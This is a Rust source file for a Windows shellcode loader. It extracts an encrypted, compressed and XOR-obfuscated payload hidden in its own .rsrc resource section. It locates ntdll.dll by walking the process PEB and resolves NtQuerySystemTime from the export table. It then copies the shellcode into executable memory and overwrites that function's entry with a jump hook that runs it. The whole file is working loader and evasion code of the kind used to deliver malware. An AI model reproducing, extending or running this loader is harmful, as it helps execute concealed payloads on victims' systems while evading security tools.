
use anyhow::{Result, bail, Context, anyhow};
use aes_gcm::{Aes256Gcm, Nonce, KeyInit, aead::{Aead, generic_array::GenericArray}};

use flate2::read::ZlibDecoder;
use std::{
    ptr, env, mem,
    fs::File, 
    ffi::CStr, 
    io::{Read, Seek, SeekFrom}
};

use ntapi::{
    ntpsapi::{NtQueryInformationProcess, PROCESS_BASIC_INFORMATION, PEB_LDR_DATA},
    ntpebteb::PEB,
    ntldr::LDR_DATA_TABLE_ENTRY,
    };



use winapi::shared::ntdef::UNICODE_STRING;
use winapi::shared::ntstatus::STATUS_SUCCESS;
use winapi::ctypes::c_void;
use winapi::um::{
    winnt::{PVOID, HANDLE, MEM_COMMIT, MEM_RESERVE, PAGE_EXECUTE_READWRITE},
    processthreadsapi::{FlushInstructionCache, GetCurrentProcess},
    memoryapi::{VirtualProtect, VirtualAlloc},
    errhandlingapi::GetLastError,

};

// PE parsing module

use modules::pe_parser;





// Extract the embedded payload from .rsrc section

fn Xtract() -> Result<(Vec<u8>, String)> {

    let exe_path = env::current_exe().context("Failed to get the executable path")?;
    let pe = pe_parser::PEFile::from_file(&exe_path).context("Failed to parse the PE file")?;


    let target_section = pe.sections.iter()
        .find(|section| section.Name.starts_with(b".rsrc"))
        .context("[!] .rsrc section is not found")?;
    
    let section_name = String::from_utf8_lossy(&target_section.Name);
    let raw_offset = target_section.PointerToRawData as usize;
    let raw_size = target_section.SizeOfRawData as usize;

    println!("[+] Found section: '{}'", section_name.trim_end_matches('\0'));
    println!("    Raw offset: 0x{:X}", raw_offset);
    println!("    Raw size: {} bytes", raw_size);

    let mut file = File::open(&exe_path)?;

    file.seek(SeekFrom::Start(raw_offset as u64))
        .context("Failed to seek to .rsrc section")?;

    let mut section_data = vec![0u8; raw_size];
    file.read_exact(&mut section_data)
        .context("Failed to read .rsrc section")?;


    // Find DATA marker
    let data_pos = section_data.windows(4)
        .position(|window| window == b"DATA")
        .context("DATA marker not found in .rsrc section")?;
    
    // Extract payload size
    let size_start = data_pos + 4;
    if size_start + 4 > section_data.len() {
        anyhow::bail!("Invalid payload size field");
    }
    
    let payload_size = u32::from_le_bytes([
        section_data[size_start],
        section_data[size_start + 1],
        section_data[size_start + 2],
        section_data[size_start + 3],
    ]) as usize;
    
    let payload_start = size_start + 4;
    let payload_end = payload_start + payload_size;
    
    
    let encrypted_payload = &section_data[payload_start..payload_end];
    

    // Find ARGS marker after payload
    
    let args_pos = section_data[payload_end..].windows(4)
        .position(|window| window == b"ARGS")
        .map(|pos| pos + payload_end)
        .context("ARGS marker not found")?;

    let args_size_start = args_pos + 4;
    if args_size_start + 4 > section_data.len() {
        anyhow::bail!("Invalid args size field");
    }

    let args_size = u32::from_le_bytes([
        section_data[args_size_start],
        section_data[args_size_start + 1],
        section_data[args_size_start + 2],
        section_data[args_size_start + 3],
    ]) as usize;

    let args_start = args_size_start + 4;
    let args_end = args_start + args_size;

    if args_end > section_data.len() {
        anyhow::bail!("Args extraction out of bounds");
    }

    let args_bytes = &section_data[args_start..args_end];
    let hollow_process = String::from_utf8_lossy(args_bytes).to_string();




    // Find KEY marker after payload
    let key_pos = section_data[args_end..].windows(4)
        .position(|window| window == b"KEY_")
        .map(|pos| pos + args_end)
        .context("KEY_ marker not found")?;
    
    let key_start = key_pos + 4;
    let key_end = key_start + 32;
    if key_end > section_data.len() {
        anyhow::bail!("Key extraction out of bounds");
    }
    let key: [u8; 32] = section_data[key_start..key_end].try_into()?;
    
    // Find IV marker after key
    let iv_pos = section_data[key_end..].windows(4)
        .position(|window| window == b"IV__")
        .map(|pos| pos + key_end)
        .context("IV__ marker not found")?;
    
    let iv_start = iv_pos + 4;
    let iv_end = iv_start + 12;
    if iv_end > section_data.len() {
        anyhow::bail!("IV extraction out of bounds");
    }
    let iv: [u8; 12] = section_data[iv_start..iv_end].try_into()?;
    

    
    println!("[+] Successfully extracted:");
    println!("    Payload size: {} bytes", payload_size);
    println!("    Key: {:02X?}...", &key[..8]);
    println!("    IV: {:02X?}", iv);
    
    // Now decrypt (you need to implement this)
    let decrypted = decrypt(encrypted_payload, &key, &iv)
        .context("Failed to decrypt payload")?;
    
    println!("[+] Decrypted payload size: {} bytes", decrypted.len());
    
    Ok((decrypted, hollow_process))

}



// Decompress and decrypt the embedded data

fn decrypt (data: &[u8], key: &[u8; 32], iv: &[u8; 12]) -> Result<Vec<u8>> {

    let cipher = Aes256Gcm::new_from_slice(key)
            .map_err(|e| {println!("[!] Error: {:?}", e);anyhow::anyhow!("[!] Failed to created cipher!")})?;
    let nonce  = GenericArray::from_slice(iv);

    let compressed = cipher.decrypt(nonce, data)
            .map_err(|e| {println!("[!] Error: {:?}", e);anyhow::anyhow!("[!] Failed to decrypt data!")})?;


    let mut decoder = ZlibDecoder::new(&compressed[..]);
    let mut decomp  = Vec::new();

    decoder.read_to_end(&mut decomp)?;
    let mut deobf = Vec::with_capacity(decomp.len());

    let xor_key: u8 = 0xAA;

    for byte in decomp {
            deobf.push(byte ^ xor_key)
        };

    Ok(deobf)

}




fn get_unicode_string(s: &UNICODE_STRING) -> Result<String> {
    if s.Buffer.is_null() || s.Length == 0 {
        return Ok(String::new());
    }

    let slice = unsafe {
        // Ensure we don't create an invalid slice
        if s.Length % 2 != 0 {
            return Ok(String::new()); 
        }
        let len = (s.Length / 2) as usize;

        std::slice::from_raw_parts(s.Buffer, len)
    };
    
    Ok(String::from_utf16_lossy(slice))
}




unsafe fn parse_local_pe(ntdll_ptr: *mut c_void) -> Result<usize> {
    println!("[+] Parsing local PE headers at {:p}...", ntdll_ptr);

    let base = ntdll_ptr as *const u8;

    // ─────────────────────────────────────────────────────────────
    // 1. DOS Header
    // ─────────────────────────────────────────────────────────────
    let dos_magic = *(base as *const u16);
    if dos_magic != 0x5A4D {
        bail!("Invalid DOS header (not MZ)");
    }
    println!("    DOS Header OK (MZ)");

    let e_lfanew = *(base.add(0x3C) as *const u32) as usize;

    // ─────────────────────────────────────────────────────────────
    // 2. NT Headers
    // ─────────────────────────────────────────────────────────────
    let pe_sig = *(base.add(e_lfanew) as *const u32);
    if pe_sig != 0x00004550 {
        bail!("Invalid PE signature");
    }

    let optional_header = base.add(e_lfanew + 0x18);
    let magic = *(optional_header as *const u16);

    // ─────────────────────────────────────────────────────────────
    // 3. Export Directory RVA
    // ─────────────────────────────────────────────────────────────
    let export_rva = match magic {
        0x20B => { // PE32+
            *(optional_header.add(0x70) as *const u32)
        }
        0x10B => { // PE32
            *(optional_header.add(0x60) as *const u32)
        }
        _ => bail!("Unknown OptionalHeader magic"),
    };

    if export_rva == 0 {
        bail!("No export directory");
    }

    println!("    Export Directory RVA: 0x{:08X}", export_rva);

    let export_dir = base.add(export_rva as usize);

    // ─────────────────────────────────────────────────────────────
    // 4. IMAGE_EXPORT_DIRECTORY fields
    // ─────────────────────────────────────────────────────────────
    let number_of_names        = *(export_dir.add(0x18) as *const u32);
    let address_of_functions  = *(export_dir.add(0x1C) as *const u32);
    let address_of_names      = *(export_dir.add(0x20) as *const u32);
    let address_of_ordinals   = *(export_dir.add(0x24) as *const u32);

    println!("    Number of named exports: {}", number_of_names);

    let names      = base.add(address_of_names as usize) as *const u32;
    let ordinals   = base.add(address_of_ordinals as usize) as *const u16;
    let functions  = base.add(address_of_functions as usize) as *const u32;

    // ─────────────────────────────────────────────────────────────
    // 5. Walking the exports
    // ─────────────────────────────────────────────────────────────
    let target = "NtQuerySystemTime"; // Our target function

    for i in 0..number_of_names {
        let name_rva = *names.add(i as usize);
        let name_ptr = base.add(name_rva as usize) as *const i8;
        let name = CStr::from_ptr(name_ptr).to_str()?;

        if name == target {
            let ordinal = *ordinals.add(i as usize) as usize;
            let func_rva = *functions.add(ordinal) as usize;
            let func_va = base.add(func_rva) as usize;

            println!("[+] Found {} at 0x{:p}", target, func_va as *const ());
            return Ok(func_va);
        }
    }

    bail!("Function {} wasn't found!", target)
}



////////////////




fn stomp(dll_base: usize, func_addr: usize, shellcode: &[u8]) -> Result<()> {
    
    unsafe {
        println!("[+] Hooking function NtQuerySystemTime at 0x{:X}...", func_addr);
        
        let allocated_addr = VirtualAlloc(
            std::ptr::null_mut(),
            shellcode.len(),
            MEM_COMMIT | MEM_RESERVE,
            PAGE_EXECUTE_READWRITE,
        );
        
        if allocated_addr.is_null() {
            bail!("[?] Failed to allocate memory for shellcode");
        }
        
        println!("[+] Allocated memory at: 0x{:X}", allocated_addr as usize);
        
        
        std::ptr::copy_nonoverlapping(shellcode.as_ptr(), allocated_addr as *mut u8, shellcode.len());

        println!("[+] Wrote {} shellcode bytes to 0x{:X}", shellcode.len(), allocated_addr as usize);
        

        
        // Change protection to write
        let mut old_protection = 0;
        VirtualProtect(
            func_addr as *mut _,
            14, // jmp instruction size
            PAGE_EXECUTE_READWRITE,
            &mut old_protection,
        );
        
        // Create hook: jmp to our shellcode
        let mut hook_bytes = Vec::new();
        hook_bytes.extend_from_slice(&[0xFF, 0x25, 0x00, 0x00, 0x00, 0x00]); // jmp [rip]
        
        let allocated_addr_usize = allocated_addr as usize;
        hook_bytes.extend_from_slice(&allocated_addr_usize.to_le_bytes()); // Our shellcode address

        std::ptr::copy_nonoverlapping(
            hook_bytes.as_ptr(),
            func_addr as *mut u8,
            hook_bytes.len(),
        );

        //Restore original protection

        VirtualProtect(
            func_addr as *mut _,
            14,
            old_protection,
            &mut old_protection,
        );
        
    

        println!("[+] HOOK INSTALLED SUCCESSFULLY at :   0x{:X}", allocated_addr as usize);
        println!("[+] Triggering hook");
    
        type NtQuerySystemTime = extern "system" fn() -> u64;
        let func: NtQuerySystemTime = std::mem::transmute(func_addr);
        
        func();

        Ok(())
    }
}



fn main() -> Result<()> {

    println!("[*] Extracting the embedded payload ...");
    let (shellcode, _) = Xtract()?;

    let process_handle: HANDLE = unsafe {GetCurrentProcess()};

    if process_handle.is_null(){
        bail!("[!] Failed to get a handle to our current process!");
        }

    println!("[+] Got a handle to process!");

    let mut pib: PROCESS_BASIC_INFORMATION = unsafe {std::mem::zeroed()};
    let mut ret_len: u32 = 0;

    let status = unsafe {
        NtQueryInformationProcess(
            process_handle,
            0,
            &mut pib as *mut _ as PVOID,
            std::mem::size_of::<PROCESS_BASIC_INFORMATION>() as u32,
            &mut ret_len
            )
    };

    
    if status != STATUS_SUCCESS {
        bail!("[!] NtQueryInformationProcess failed"); 

    }
    

    let peb_addr = pib.PebBaseAddress;
    let peb: &PEB = unsafe { &*peb_addr };
    let ldr = peb.Ldr;
    let ldr_data: &PEB_LDR_DATA = unsafe { &*ldr };

    println!("[*] Local PEB at: {:?}", peb_addr);
    println!("[*] LDR pointer at: {:?}", ldr);

    
    let modules_list = ldr_data.InLoadOrderModuleList;
    let mut current_module = modules_list.Flink;
    let list_head = current_module; // Save the head to know when we've looped

    println!("[+] Walking modules list ...");

    loop {

        let entry_head_addr = current_module as usize;
        let data_entry      = unsafe { &*(entry_head_addr as *const LDR_DATA_TABLE_ENTRY) };


        let dll_name = get_unicode_string(&data_entry.BaseDllName)?;

        if dll_name.to_lowercase() == "ntdll.dll" {
            
            println!("[*] Found the target DLL ntdll.dll at the address: {:?}", data_entry.DllBase);

            let func_addr = unsafe {parse_local_pe(data_entry.DllBase)?};

            stomp(data_entry.DllBase as usize, func_addr, &shellcode)?;
            

        }


        current_module = data_entry.InLoadOrderLinks.Flink;
    
    // If we're back at the head, we've completed the circle
        if current_module as usize == list_head as usize {
            break;
        }
    }   

    Ok(())

}

